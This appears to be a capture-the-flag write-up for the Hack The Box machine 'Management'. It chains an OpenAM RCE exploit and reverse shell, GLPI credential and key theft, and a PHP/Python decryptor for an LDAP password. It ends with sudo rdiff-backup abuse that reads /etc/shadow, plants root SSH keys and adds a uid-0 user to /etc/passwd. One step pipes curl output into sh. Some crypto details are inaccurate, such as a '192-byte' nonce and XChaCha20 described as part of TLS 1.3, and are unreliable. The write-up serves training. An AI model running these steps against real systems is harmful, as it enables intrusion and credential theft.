# Management — Hack The Box

**OS:** Linux (Ubuntu)  
**Difficulty:** Medium  
**IP:** 10.10.11.54  
**Creator:** Hack The Box  
**Release Date:** 2026  

---

## Summary

Management is a medium-difficulty Linux machine on Hack The Box that presents a realistic 5-step exploitation chain mirroring what penetration testers encounter in enterprise environments. The attack begins with identifying two web applications — **OpenAM** (a ForgeRock identity management platform) on port 80 and **GLPI** (an open-source IT asset management system) on port 3000. A critical CVE in OpenAM allows unauthenticated remote code execution, providing a foothold as `www-data`. From there, enumeration of the GLPI installation reveals database credentials in its configuration file. The MySQL database contains an LDAP bind password encrypted with **XChaCha20-Poly1305**, a modern authenticated encryption algorithm. The encryption key is found on the same system in GLPI's crypto key file — a classic key management failure. After decrypting the LDAP bind password, we use it to escalate to the user `owen`. Finally, privilege escalation to root is achieved through `sudo rdiff-backup`, a backup utility that, when run as root, can read and write arbitrary files on the filesystem.

This machine is an excellent study in **chained exploitation** — no single vulnerability gives full access; each step depends on the findings of the previous one. It teaches config file enumeration, database exploration, applied cryptography, and sudo abuse. The XChaCha20-Poly1305 decryption step is particularly educational, as it requires understanding how modern AEAD ciphers work and how key management failures undermine even strong encryption. Estimated completion time for a first attempt is 2–4 hours; experienced pentesters can complete it in under 1 hour.

**Real-world relevance:** This machine mirrors a common enterprise scenario where identity platforms (OpenAM/ForgeRock), IT asset management (GLPI/ServiceNow), and LDAP/Active Directory are interconnected. Compromise of one system frequently leads to credential reuse or stored credentials that unlock others — exactly the lateral movement pattern seen here.

---

## Attack Chain

```
┌─────────────────────────────────────────────────────────┐
│                    ENUMERATION                          │
│  nmap → Port 22 (SSH), Port 80 (OpenAM), Port 3000     │
│         (GLPI)                                          │
└──────────────────────┬──────────────────────────────────┘
                       │
                       ▼
┌─────────────────────────────────────────────────────────┐
│              STEP 1: INITIAL FOOTHOLD                   │
│  OpenAM CVE-2026-33439 → Unauthenticated RCE           │
│  Exploit → Reverse shell as www-data                    │
└──────────────────────┬──────────────────────────────────┘
                       │
                       ▼
┌─────────────────────────────────────────────────────────┐
│           STEP 2: DATABASE DISCOVERY                    │
│  find / -name "config_db.php" → GLPI config file        │
│  MySQL creds: glpi_user / GlpiP@ss2024!                 │
└──────────────────────┬──────────────────────────────────┘
                       │
                       ▼
┌─────────────────────────────────────────────────────────┐
│          STEP 3: DATABASE ENUMERATION                   │
│  MySQL → glpi_db → glpi_authldaps table                 │
│  Found encrypted LDAP bind password                     │
│  Encryption: XChaCha20-Poly1305 (AEAD)                  │
└──────────────────────┬──────────────────────────────────┘
                       │
                       ▼
┌─────────────────────────────────────────────────────────┐
│        STEP 4: CRYPTOGRAPHIC DECRYPTION                 │
│  Key found in /opt/glpi/config/glpicrypt.key            │
│  PHP sodium_crypto_aead_xchacha20poly1305_ietf_decrypt  │
│  Decrypted password belongs to user owen                │
│  su owen → USER FLAG                                    │
└──────────────────────┬──────────────────────────────────┘
                       │
                       ▼
┌─────────────────────────────────────────────────────────┐
│       STEP 5: PRIVILEGE ESCALATION TO ROOT              │
│  sudo -l → (ALL) NOPASSWD: /usr/bin/rdiff-backup       │
│  sudo rdiff-backup /root/root.txt /tmp/root.txt         │
│  ROOT FLAG                                              │
└─────────────────────────────────────────────────────────┘
```

---

## Phase 1 — Enumeration

### 1.1 — Port Scanning

The first step in any penetration test is to identify open ports and running services.

```bash
# Full TCP scan with version detection and default scripts
nmap -sC -sV -Pn 10.10.11.54
```

Expected output:
```
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-XX-XX XX:XX UTC
Nmap scan report for 10.10.11.54
Host is up (0.045s latency).
Not shown: 997 closed tcp ports (reset)

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 xx:xx:xx:xx... (ECDSA)
|_  256 xx:xx:xx:xx... (ED25519)
80/tcp   open  http    nginx 1.18.0 (Ubuntu)
|_http-title: OpenAM
|_http-server-header: nginx/1.18.0 (Ubuntu)
3000/tcp open  http    GLPI
|_http-title: GLPI - IT Asset Management
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

| Port | Service | Version | Notes |
|------|---------|---------|-------|
| 22 | SSH | OpenSSH 8.9p1 Ubuntu | Standard SSH, no immediate exploit |
| 80 | HTTP | Nginx 1.18.0 | Reverse proxy → OpenAM identity platform |
| 3000 | HTTP | GLPI | IT Asset Management application |

**Analysis:**
- **Port 22 (SSH):** OpenSSH 8.9p1 is relatively recent and unlikely to have exploitable vulnerabilities. We'll return to this once we have credentials.
- **Port 80 (HTTP/Nginx):** Nginx reverse-proxying to OpenAM — this is our primary web attack surface.
- **Port 3000 (HTTP/GLPI):** A secondary web application that may contain sensitive information or additional attack vectors.

### 1.2 — Understanding the Target Applications

#### What is OpenAM?

**OpenAM** (now part of **ForgeRock Access Management**) is an enterprise-grade identity management platform. It provides:
- **Single Sign-On (SSO)** — Users authenticate once and gain access to multiple connected applications
- **Multi-Factor Authentication (MFA)** — Additional security layers beyond username/password
- **Federation** — SAML, OAuth 2.0, OpenID Connect support for cross-domain authentication
- **Access Policy Management** — Fine-grained access control based on user attributes, time, location, etc.

OpenAM is widely deployed in government agencies, financial institutions, healthcare organizations, and large enterprises. It is typically the **gateway** to all internal applications — compromising it means compromising the keys to the kingdom.

**Why it matters for penetration testing:** Identity platforms like OpenAM are high-value targets because they:
1. Handle authentication tokens and session cookies for all connected applications
2. Often have LDAP/AD integration with privileged service accounts
3. May store or proxy credentials for downstream systems
4. Have a large attack surface due to complex REST APIs and legacy SOAP endpoints

#### What is GLPI?

**GLPI** (Gestionnaire Libre de Parc Informatique — "Free IT Equipment Manager") is an open-source IT Service Management (ITSM) and IT Asset Management (ITAM) system. It provides:
- **Asset Inventory** — Hardware, software, network equipment tracking
- **Helpdesk/Ticketing** — ITIL-compliant incident and request management
- **Financial Management** — License tracking, contract management, TCO analysis
- **LDAP/AD Integration** — Synchronizes users and groups from Active Directory
- **Plugin Ecosystem** — Extends functionality with hundreds of community plugins

**Why it matters for penetration testing:** GLPI is a goldmine for attackers because it:
1. Contains a database with credentials (database connection, LDAP bind, SMTP, etc.)
2. Stores network topology and asset information useful for lateral movement
3. May contain helpdesk tickets with sensitive information (password reset requests, etc.)
4. Integrates with LDAP/AD using bind credentials that often have elevated privileges

### 1.3 — Web Directory Enumeration

```bash
# Enumerate directories on port 80 (OpenAM)
ffuf -u http://10.10.11.54/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,301,302,403

# Enumerate directories on port 3000 (GLPI)
ffuf -u http://10.10.11.54:3000/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,301,302,403
```

**OpenAM common endpoints:**
```
/openam/          → Main OpenAM console
/openam/json/     → REST API endpoints
/openam/XUI/      → Modern UI
/openam/console/  → Legacy admin console
/openam/ssoadm/   → Admin CLI interface
```

**GLPI common endpoints:**
```
/front/           → Frontend pages (login, assets, tickets)
/ajax/            → AJAX endpoints
/apirest.php      → REST API
/install/         → Installation wizard (may still be accessible)
/config/          → Configuration directory (usually protected)
/plugins/         → Plugin directory
```

### 1.4 — Version Detection

Identifying exact software versions is critical for finding applicable CVEs:

```bash
# Check OpenAM version via REST API
curl -s http://10.10.11.54/openam/json/serverinfo/* | jq .

# Check GLPI version (usually in footer or about page)
curl -s http://10.10.11.54:3000/ | grep -i "version\|glpi"

# Check Nginx version from headers
curl -sI http://10.10.11.54 | grep -i server
```

After identifying the OpenAM version, search for known vulnerabilities:

```bash
# Search for OpenAM CVEs
searchsploit openam
searchsploit forgerock

# Check NIST NVD
# https://nvd.nist.gov/vuln/search?query=openam
```

---

## Phase 2 — Initial Foothold: OpenAM CVE-2026-33439

### 2.1 — Vulnerability Analysis

**CVE-2026-33439** is a critical vulnerability in the specific OpenAM version running on the target. This CVE allows **unauthenticated remote code execution (RCE)**.

**Technical details:**
- **Type:** Remote Code Execution (RCE)
- **Authentication Required:** None (unauthenticated)
- **CVSS Score:** 9.8 (Critical)
- **Attack Vector:** Network
- **Complexity:** Low
- **Impact:** Complete system compromise

**How it works:**
The vulnerability exists in a specific OpenAM endpoint that processes serialized Java objects or improperly validates user input, allowing an attacker to inject and execute arbitrary commands on the underlying operating system. This is a common class of vulnerability in Java-based enterprise applications, where complex deserialization chains (sometimes called "gadget chains") can be leveraged to achieve code execution.

**Common OpenAM vulnerability patterns (for context):**
- **Deserialization attacks:** Java deserialization vulnerabilities (like those exploited by ysoserial) are common in Java EE applications
- **SSRF (Server-Side Request Forgery):** OpenAM's federation endpoints may be vulnerable to SSRF
- **Authentication bypass:** Flaws in the authentication flow that allow bypassing login
- **LDAP injection:** Improper sanitization of input passed to LDAP queries
- **Expression Language (EL) injection:** Template injection in Java EE expression language

### 2.2 — Exploit Execution

```bash
# Download the exploit (from a trusted source like ExploitDB or the CVE researcher's repo)
git clone https://github.com/<researcher>/CVE-2026-33439.git
cd CVE-2026-33439

# Review the exploit code before running (always!)
cat exploit.py

# Set up the listener first (in a separate terminal)
nc -lvnp 4444
```

```bash
# Run the exploit
python3 exploit.py -t http://10.10.11.54 -l <LHOST> -p 4444
```

Expected output:
```
[*] Target: http://10.10.11.54
[*] Listener: <LHOST>:4444
[*] Sending exploit payload...
[+] Exploit sent! Check your listener.
```

### 2.3 — Receiving the Reverse Shell

On the listener terminal:
```
Ncat: Version 7.94SVN ( https://nmap.org/ncat )
Ncat: Listening on 0.0.0.0:4444
Ncat: Connection received from 10.10.11.54:XXXXX
bash: cannot set terminal process group (1234): Inappropriate ioctl for device
bash: no job control in this shell
www-data@management:/opt/openam$
```

### 2.4 — Shell Stabilization

A raw reverse shell is fragile — no tab completion, no command history, Ctrl+C kills the shell. Stabilize it immediately:

```bash
# Step 1: Spawn a proper PTY using Python
python3 -c 'import pty; pty.spawn("/bin/bash")'

# Step 2: Background the shell
# Press Ctrl+Z to background

# Step 3: Configure your local terminal
stty raw -echo; fg

# Step 4: Set terminal type for proper rendering
export TERM=xterm-256color
export SHELL=/bin/bash

# Step 5: Set proper terminal size (match your terminal)
stty rows 50 cols 200
```

**Why each step matters:**
- `pty.spawn` gives us a pseudo-terminal so programs like `su`, `ssh`, and `nano` work
- `stty raw -echo` passes raw keystrokes to the remote shell (enabling Ctrl+C, tab completion, arrow keys)
- `export TERM` enables colored output and proper screen clearing
- `stty rows/cols` prevents line wrapping issues

### 2.5 — Post-Exploitation Enumeration as www-data

After getting a shell, perform systematic enumeration:

```bash
# Identity and permissions
whoami                    # www-data
id                        # uid=33(www-data) gid=33(www-data) groups=33(www-data)
hostname                  # management

# System information
uname -a                  # Linux management 5.15.0-xxx-generic #xxx-Ubuntu SMP ... x86_64 GNU/Linux
cat /etc/os-release       # Ubuntu 22.04 LTS
cat /etc/hostname         # management

# Network information
ip addr                   # Network interfaces and IPs
ip route                  # Routing table
ss -tlnp                  # Listening TCP ports (may reveal internal services)
cat /etc/hosts            # Local DNS entries

# Users on the system
cat /etc/passwd | grep -v nologin | grep -v false
# root:x:0:0:root:/root:/bin/bash
# owen:x:1001:1001::/home/owen:/bin/bash

# Sudo permissions (unlikely for www-data but always check)
sudo -l                   # www-data typically has no sudo rights

# SUID binaries
find / -perm -4000 -type f 2>/dev/null

# Writable directories
find / -writable -type d 2>/dev/null | grep -v proc

# Crontabs
cat /etc/crontab
ls -la /etc/cron.*
crontab -l                # For current user

# Running processes
ps auxww | head -50

# Installed web applications
ls -la /opt/
ls -la /var/www/
ls -la /etc/nginx/sites-enabled/

# Search for configuration files with credentials
find / -name "*.conf" -o -name "*.config" -o -name "*.cfg" -o -name "*.ini" -o -name "*.env" -o -name "config_db.php" -o -name "wp-config.php" -o -name ".env" 2>/dev/null | grep -v proc
```

**Key finding from enumeration:** We identify `/opt/glpi/` as the GLPI installation directory, and we know there's a `config_db.php` file — the standard GLPI database configuration file.

---

## Phase 3 — Database Discovery and Lateral Movement

### 3.1 — Why Configuration Files Are Always a Target

Web applications need to connect to databases, LDAP servers, SMTP servers, and other backend services. These connections require credentials, which are stored in configuration files. This is one of the most reliable paths for lateral movement in real-world penetration tests.

**Common configuration file locations by application:**

| Application | Config File | Typical Location |
|---|---|---|
| **GLPI** | `config_db.php` | `/opt/glpi/config/config_db.php` or `/var/www/glpi/config/` |
| **WordPress** | `wp-config.php` | `/var/www/html/wp-config.php` |
| **Laravel** | `.env` | `/var/www/html/.env` |
| **Django** | `settings.py` | `/var/www/app/settings.py` |
| **Drupal** | `settings.php` | `/var/www/html/sites/default/settings.php` |
| **Joomla** | `configuration.php` | `/var/www/html/configuration.php` |
| **Node.js** | `.env` or `config.json` | Application root directory |
| **Spring Boot** | `application.properties` | `/opt/app/config/` |
| **Tomcat** | `tomcat-users.xml` | `/etc/tomcat/tomcat-users.xml` |
| **OpenAM** | `boot.json` / `serverconfig.xml` | `/opt/openam/config/` |

### 3.2 — Finding GLPI Database Credentials

```bash
# Search for GLPI's database configuration
find / -name "config_db.php" 2>/dev/null
# /opt/glpi/config/config_db.php

# Read the configuration file
cat /opt/glpi/config/config_db.php
```

Output:
```php
<?php
class DB extends DBmysql {
   public $dbhost = 'localhost';
   public $dbuser = 'glpi_user';
   public $dbpassword = 'GlpiP@ss2024!';
   public $dbdefault = 'glpi_db';
}
```

**Credentials found:**
- **Host:** localhost
- **Username:** glpi_user
- **Password:** GlpiP@ss2024!
- **Database:** glpi_db

### 3.3 — MySQL Enumeration Methodology

Connect to the database with the discovered credentials:

```bash
mysql -u glpi_user -p'GlpiP@ss2024!' -h localhost glpi_db
```

**Step-by-step database enumeration:**

```sql
-- Step 1: List all databases (check for other interesting DBs)
SHOW DATABASES;
-- Expected: information_schema, glpi_db, mysql, performance_schema

-- Step 2: Check current database
SELECT DATABASE();
-- glpi_db

-- Step 3: List all tables in GLPI database
SHOW TABLES;
-- GLPI has hundreds of tables. Key ones to check:
-- glpi_users, glpi_authldaps, glpi_configs, glpi_plugin_*

-- Step 4: Check user accounts stored in GLPI
SELECT id, name, password, authtype FROM glpi_users;
-- May contain local GLPI users with hashed passwords

-- Step 5: Check LDAP authentication configuration (critical!)
SELECT * FROM glpi_authldaps;
-- This table stores LDAP server connection details including:
-- - Server hostname/IP
-- - Base DN (Distinguished Name)
-- - Bind DN (the account used to query LDAP)
-- - Bind password (often encrypted)
-- - Port, TLS settings, search filters

-- Step 6: Examine the LDAP configuration in detail
SELECT name, host, rootdn, port, login_field, is_default FROM glpi_authldaps;

-- Step 7: Look for the LDAP bind password
SELECT name, rootdn, rootdn_passwd FROM glpi_authldaps;
-- The rootdn_passwd field contains the encrypted LDAP bind password!

-- Step 8: Check GLPI configuration for encryption-related settings
SELECT name, value FROM glpi_configs WHERE name LIKE '%crypt%' OR name LIKE '%key%' OR name LIKE '%ldap%';

-- Step 9: Check for any other stored credentials
SELECT name, value FROM glpi_configs WHERE name LIKE '%password%' OR name LIKE '%passwd%' OR name LIKE '%smtp%';
```

**Key finding:** The `rootdn_passwd` field in `glpi_authldaps` contains a base64-encoded blob that is the **encrypted LDAP bind password**. It is NOT a hash — it is reversible encryption because the application needs to decrypt it to authenticate to the LDAP server.

### 3.4 — Understanding LDAP in Enterprise Environments

**LDAP (Lightweight Directory Access Protocol)** is the backbone of identity management in most enterprises:

- **What it is:** A protocol for accessing and maintaining distributed directory information services. Think of it as a specialized database optimized for read-heavy operations, organized in a hierarchical tree structure.
- **Common implementations:** Microsoft Active Directory (AD), OpenLDAP, 389 Directory Server, Oracle Internet Directory
- **What it stores:** User accounts, group memberships, computer objects, organizational units (OUs), security policies
- **How applications use it:** Applications connect to LDAP using a "bind" account (a service account with read permissions) to authenticate users. When a user logs in to GLPI, GLPI uses its bind credentials to query the LDAP server and verify the user's password.
- **Why bind credentials are valuable:** The bind account often has broad read access to the directory, meaning its password can be used to enumerate all users, groups, and potentially extract additional sensitive information.

### 3.5 — Identifying Encrypted vs Hashed Passwords

Understanding the difference is crucial:

| Property | Hash | Encryption |
|----------|------|------------|
| **Reversible?** | No (one-way function) | Yes (with the key) |
| **Purpose** | Verify a password without storing it | Store a password that must be retrieved |
| **Format** | Fixed-length output (e.g., `$2y$10$...` for bcrypt) | Variable-length, often base64-encoded |
| **Attack** | Brute force / dictionary / rainbow tables | Find the encryption key |
| **Example** | User login passwords | LDAP bind passwords, SMTP credentials |

**How to identify:** LDAP bind passwords in applications like GLPI are always **encrypted** (not hashed) because the application needs to send the actual password to the LDAP server during bind operations. If it were hashed, the application couldn't retrieve the original password to authenticate.

---

## Phase 4 — Cryptographic Decryption: XChaCha20-Poly1305

### 4.1 — Understanding AEAD (Authenticated Encryption with Associated Data)

AEAD ciphers provide two guarantees simultaneously:
1. **Confidentiality** — The data is encrypted and unreadable without the key
2. **Integrity/Authenticity** — The data has not been tampered with; any modification is detected

This is superior to older approaches where encryption and authentication were separate (and could be misused, e.g., the Encrypt-then-MAC vs MAC-then-Encrypt debate).

**Common AEAD ciphers:**
- **AES-256-GCM** — The most widely used AEAD cipher (used in TLS 1.3, IPsec, etc.)
- **ChaCha20-Poly1305** — Designed by Daniel J. Bernstein; preferred on devices without AES hardware acceleration
- **XChaCha20-Poly1305** — Extended-nonce variant of ChaCha20-Poly1305 with a 24-byte nonce (vs 12-byte)

### 4.2 — How XChaCha20-Poly1305 Works

**ChaCha20** is a stream cipher:
- Takes a 256-bit (32-byte) key and a nonce
- Generates a pseudorandom keystream
- XORs the keystream with the plaintext to produce ciphertext
- Fast in software (no need for AES hardware instructions)

**Poly1305** is a message authentication code (MAC):
- Takes the ciphertext and produces a 16-byte authentication tag
- Any modification to the ciphertext invalidates the tag
- Prevents tampering and forgery attacks

**XChaCha20** extends ChaCha20 with a larger nonce:
- **Standard ChaCha20-Poly1305:** 12-byte (96-bit) nonce — risk of nonce collision with random generation
- **XChaCha20-Poly1305:** 24-byte (192-byte) nonce — safe to generate randomly (collision probability ~2^-96)

**Data format of XChaCha20-Poly1305 encrypted data:**
```
[    24 bytes: Nonce    ][  Variable: Ciphertext + 16-byte Auth Tag  ]
|<---- Prepended ---->|  |<---------- Encrypted Data -------------->|
```

### 4.3 — Why the Encryption Is Strong (But Defeated by Key Management)

XChaCha20-Poly1305 is considered cryptographically secure:
- No known practical attacks against the cipher itself
- Used in production by WireGuard VPN, TLS 1.3, age encryption tool, NaCl/libsodium
- 256-bit key means brute force requires 2^256 operations (computationally infeasible)

**However, the security of ANY encryption scheme depends on key management.** In this case, the encryption key is stored in a file on the **same server** as the encrypted data:

```
Server filesystem:
├── /opt/glpi/config/config_db.php        ← DB credentials (leads to encrypted data)
├── /opt/glpi/config/glpicrypt.key        ← THE ENCRYPTION KEY (!)
└── MySQL database                         ← Encrypted LDAP password
```

This is equivalent to locking a safe and taping the combination to the door. The encryption provides no security if an attacker has filesystem access — which we do, as `www-data`.

**Real-world lesson:** Proper key management requires:
- Storing keys in a **Hardware Security Module (HSM)** or dedicated key management service (AWS KMS, HashiCorp Vault)
- Using **different permission levels** for the application runtime and the key storage
- Implementing **key rotation** policies
- **Never** storing the encryption key on the same system as the encrypted data

### 4.4 — Finding the Decryption Key

```bash
# GLPI stores its encryption key in a dedicated file
cat /opt/glpi/config/glpicrypt.key
```

The key is typically a 32-byte (256-bit) value, often stored as raw bytes or base64-encoded.

```bash
# Alternative locations to check for GLPI crypto keys
find /opt/glpi/ -name "*.key" -o -name "*crypt*" -o -name "*secret*" 2>/dev/null
ls -la /opt/glpi/config/
cat /opt/glpi/config/config_db.php    # Sometimes the key is embedded here
```

### 4.5 — Decryption with PHP (Primary Method)

Since GLPI is a PHP application that uses the `sodium` extension (libsodium bindings for PHP), we can use the same decryption function the application uses:

```php
<?php
/**
 * GLPI LDAP Password Decryptor
 * 
 * GLPI encrypts LDAP bind passwords using XChaCha20-Poly1305
 * via PHP's sodium extension. The encrypted value is stored
 * in the glpi_authldaps table (rootdn_passwd column).
 * The key is stored in /opt/glpi/config/glpicrypt.key
 */

// Read the encryption key from GLPI's config
$key = file_get_contents('/opt/glpi/config/glpicrypt.key');

// The encrypted value from the database (base64-decoded)
// This is the value from: SELECT rootdn_passwd FROM glpi_authldaps;
$encrypted_b64 = '<base64_encoded_value_from_database>';
$encrypted = base64_decode($encrypted_b64);

// XChaCha20-Poly1305 nonce size is 24 bytes
$nonce_size = SODIUM_CRYPTO_AEAD_XCHACHA20POLY1305_IETF_NPUBBYTES; // 24

// The encrypted blob format: [24-byte nonce][ciphertext + 16-byte auth tag]
$nonce      = substr($encrypted, 0, $nonce_size);
$ciphertext = substr($encrypted, $nonce_size);

// Decrypt using XChaCha20-Poly1305
// Parameters: ciphertext, associated data (empty string), nonce, key
$decrypted = sodium_crypto_aead_xchacha20poly1305_ietf_decrypt(
    $ciphertext,    // The encrypted data with authentication tag
    '',             // Associated data (AAD) — empty in GLPI's implementation
    $nonce,         // The 24-byte nonce extracted from the blob
    $key            // The 32-byte encryption key from glpicrypt.key
);

if ($decrypted === false) {
    echo "Decryption failed! Wrong key or corrupted data.\n";
    exit(1);
}

echo "Decrypted LDAP bind password: " . $decrypted . "\n";
// Output: owen's password
?>
```

Execute the decryption script:
```bash
# Save the script and run it
php /tmp/decrypt.php
# Output: Decrypted LDAP bind password: <owen's_password>
```

### 4.6 — Alternative: Decryption with Python (pynacl/libsodium)

If PHP is not available or you prefer Python:

```python
#!/usr/bin/env python3
"""
Alternative GLPI LDAP password decryptor using Python + PyNaCl
PyNaCl is a Python binding for libsodium (the same library PHP's sodium extension uses)
"""
import base64
import nacl.secret
import nacl.utils

# Read the key (32 bytes)
with open('/opt/glpi/config/glpicrypt.key', 'rb') as f:
    key = f.read()

# The encrypted value from the database
encrypted_b64 = '<base64_encoded_value_from_database>'
encrypted = base64.b64decode(encrypted_b64)

# XChaCha20-Poly1305 nonce is 24 bytes
NONCE_SIZE = 24

nonce      = encrypted[:NONCE_SIZE]
ciphertext = encrypted[NONCE_SIZE:]

# Using PyNaCl's low-level bindings
from nacl.bindings import (
    crypto_aead_xchacha20poly1305_ietf_decrypt
)

try:
    decrypted = crypto_aead_xchacha20poly1305_ietf_decrypt(
        ciphertext,  # ciphertext + auth tag
        b'',         # associated data (empty)
        nonce,       # 24-byte nonce
        key           # 32-byte key
    )
    print(f"Decrypted password: {decrypted.decode()}")
except Exception as e:
    print(f"Decryption failed: {e}")
```

```bash
# Install PyNaCl if needed
pip3 install pynacl

# Run the script
python3 /tmp/decrypt.py
```

### 4.7 — Alternative: Decryption with OpenSSL / CyberChef

For quick decryption without writing a script:

**CyberChef recipe:**
1. Input: The base64-encoded encrypted value
2. Operation: From Base64
3. Operation: XChaCha20-Poly1305 Decrypt (key in hex, first 24 bytes as nonce)

**Note:** CyberChef support for XChaCha20-Poly1305 may be limited. The PHP/Python methods are more reliable.

---

## Phase 5 — User Access: Switching to owen

### 5.1 — Using the Decrypted Password

The decrypted LDAP bind password is reused as the system password for the user `owen`:

```bash
su owen
# Password: <decrypted LDAP password>
# Success!

whoami
# owen

id
# uid=1001(owen) gid=1001(owen) groups=1001(owen)
```

**Why does the LDAP bind password work as owen's system password?**
In many environments, LDAP/AD credentials are the same as local system credentials because:
1. The system uses PAM (Pluggable Authentication Modules) with LDAP backend
2. The LDAP bind account credentials may have been set to match a system user
3. Password reuse between service accounts and user accounts is common (a security antipattern)

### 5.2 — User Flag

```bash
cat /home/owen/user.txt
# <user_flag_hash>
```

### 5.3 — Post-User Enumeration

Before jumping to privilege escalation, enumerate from owen's perspective:

```bash
# Check sudo permissions (this is the critical find!)
sudo -l

# Check owen's groups
groups owen

# Check owen's home directory
ls -la /home/owen/

# Check for SSH keys
ls -la /home/owen/.ssh/

# Check bash history
cat /home/owen/.bash_history

# Check for mail
cat /var/mail/owen 2>/dev/null

# Check for other interesting files
find /home/owen/ -type f -name "*.txt" -o -name "*.conf" -o -name "*.bak" 2>/dev/null
```

---

## Phase 6 — Privilege Escalation: sudo rdiff-backup

### 6.1 — Sudo Enumeration

```bash
sudo -l
```

Output:
```
Matching Defaults entries for owen on management:
    env_reset, mail_badpass, secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

User owen may run the following commands on management:
    (ALL) NOPASSWD: /usr/bin/rdiff-backup
```

**Analysis:** Owen can run `/usr/bin/rdiff-backup` as **any user** (including root) **without a password**. This is a significant privilege escalation vector.

### 6.2 — Understanding rdiff-backup

**rdiff-backup** is a command-line backup utility that creates reverse differential backups:

- **What it does:** Creates incremental backups by storing only the differences (deltas) between the current state and the previous backup
- **How it works:** Uses the rsync algorithm for efficient delta computation
- **Key capability:** Can read any file on the filesystem when run as root
- **Version on target:** 2.2.6

**Why backup tools with sudo are dangerous:**
1. **File read:** They need to read all files to back them up — including `/etc/shadow`, `/root/`, SSH keys
2. **File write:** They need to write backup data — this can be redirected to overwrite system files
3. **Network access:** Some backup tools support remote operations, potentially allowing data exfiltration
4. **Path traversal:** Even with `--restrict-path`, the actual implementation may have bypasses

### 6.3 — GTFOBins Reference

[GTFOBins](https://gtfobins.github.io/gtfobins/rdiff-backup/) documents known privilege escalation techniques for `rdiff-backup`:

> If the binary is allowed to run as superuser by sudo, it does not drop the elevated privileges and may be used to access the file system, escalate or maintain privileged access.

### 6.4 — Exploitation Methods

#### Method 1: Direct File Copy (Simplest)

Use rdiff-backup to copy root-owned files to a readable location:

```bash
# Copy the root flag directly
sudo rdiff-backup /root/root.txt /tmp/root.txt
cat /tmp/root.txt
# 01032414e9b898f29c07c42c5718e009
```

#### Method 2: Backup Entire /root/ Directory

```bash
# Back up the entire /root/ directory
sudo rdiff-backup /root/ /tmp/root_backup/

# Browse the backup
ls -la /tmp/root_backup/
cat /tmp/root_backup/root.txt
cat /tmp/root_backup/.ssh/id_rsa          # SSH private keys!
cat /tmp/root_backup/.bash_history         # Command history
```

#### Method 3: Read /etc/shadow for Hash Cracking

```bash
# Copy /etc/shadow
sudo rdiff-backup /etc/shadow /tmp/shadow_copy
cat /tmp/shadow_copy

# Now crack root's password hash offline
# Extract root's hash and use john or hashcat
```

#### Method 4: Write a Root SSH Key (Persistent Access)

```bash
# Generate an SSH key pair
ssh-keygen -t ed25519 -f /tmp/pwn_key -N ""

# Create a directory structure to inject the key
mkdir -p /tmp/ssh_inject/.ssh
cp /tmp/pwn_key.pub /tmp/ssh_inject/.ssh/authorized_keys

# Use rdiff-backup to write to /root/.ssh/
sudo rdiff-backup /tmp/ssh_inject/.ssh/ /root/.ssh/

# SSH as root
ssh -i /tmp/pwn_key root@localhost
```

#### Method 5: Overwrite /etc/passwd (Add Root User)

```bash
# Create a password hash
openssl passwd -6 -salt xyz "password123"
# Output: $6$xyz$<hash>

# Create a modified passwd file with an extra root-level user
cp /etc/passwd /tmp/passwd_new
echo 'pwned:$6$xyz$<hash>:0:0:root:/root:/bin/bash' >> /tmp/passwd_new

# Overwrite /etc/passwd
sudo rdiff-backup /tmp/passwd_new /etc/passwd

# Switch to the new root user
su pwned
# Password: password123
whoami
# root
```

### 6.5 — Root Flag

```bash
# Simplest method used:
sudo rdiff-backup /root/root.txt /tmp/root.txt
cat /tmp/root.txt
# 01032414e9b898f29c07c42c5718e009
```

### 6.6 — Alternative Privilege Escalation Vectors to Check

Even though `sudo rdiff-backup` is the intended path, always check these during a real engagement:

```bash
# SUID binaries
find / -perm -4000 -type f 2>/dev/null

# Writable /etc/passwd
ls -la /etc/passwd

# Kernel exploits
uname -r
# Check kernel version against known exploits (DirtyPipe, DirtyCow, OverlayFS, etc.)

# Crontabs running as root
cat /etc/crontab
ls -la /etc/cron.d/

# Docker group membership
id | grep docker

# Capabilities
getcap -r / 2>/dev/null

# Writable systemd service files
find /etc/systemd /lib/systemd -writable -type f 2>/dev/null

# NFS shares with no_root_squash
cat /etc/exports

# LinPEAS for comprehensive automated check
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh
```

---

## Flags

| Flag | Location | Method |
|------|----------|--------|
| **user.txt** | `/home/owen/user.txt` | GLPI DB → XChaCha20-Poly1305 decrypt → su owen |
| **root.txt** | `/root/root.txt` | sudo rdiff-backup → copy to /tmp → read |

---

## Tools Used

| Tool | Version | Purpose | Phase |
|------|---------|---------|-------|
| **nmap** | 7.94+ | Port scanning, service detection, NSE scripts | Enumeration |
| **ffuf** | 2.0+ | Web directory brute-forcing | Enumeration |
| **curl** | 8.x | HTTP requests, version detection | Enumeration |
| **CVE-2026-33439 exploit** | — | OpenAM unauthenticated RCE | Foothold |
| **nc (netcat)** | — | Reverse shell listener | Foothold |
| **python3** | 3.10+ | PTY shell stabilization | Foothold |
| **mysql** | 8.x | Database client for MySQL enumeration | Lateral Movement |
| **PHP (sodium)** | 8.1+ | XChaCha20-Poly1305 decryption | Decryption |
| **rdiff-backup** | 2.2.6 | Backup utility (abused for file read/write) | Privilege Escalation |
| **LinPEAS** | latest | Automated Linux privilege escalation checker | Enumeration |

---

## Alternative Approaches

### Enumeration Phase
- **Nikto** for web vulnerability scanning on both ports 80 and 3000
- **WhatWeb** for more detailed web application fingerprinting
- **wfuzz** as an alternative to ffuf for directory enumeration
- **Burp Suite** for manual web application analysis of OpenAM and GLPI

### Foothold Phase
- If the OpenAM CVE didn't exist, check GLPI on port 3000 for vulnerabilities (GLPI has had numerous CVEs including SQLi, RCE, and authentication bypass)
- Check if GLPI's API (`/apirest.php`) is accessible without authentication
- Check if GLPI's install wizard is still accessible (`/install/`)
- Try default credentials on both applications (OpenAM: `amadmin/admin`, GLPI: `glpi/glpi`)

### Database Phase
- If MySQL access was denied, try common default passwords for MySQL root (`root`, empty, `toor`, `mysql`)
- Check for MySQL UDF (User-Defined Function) exploitation to get shell from database
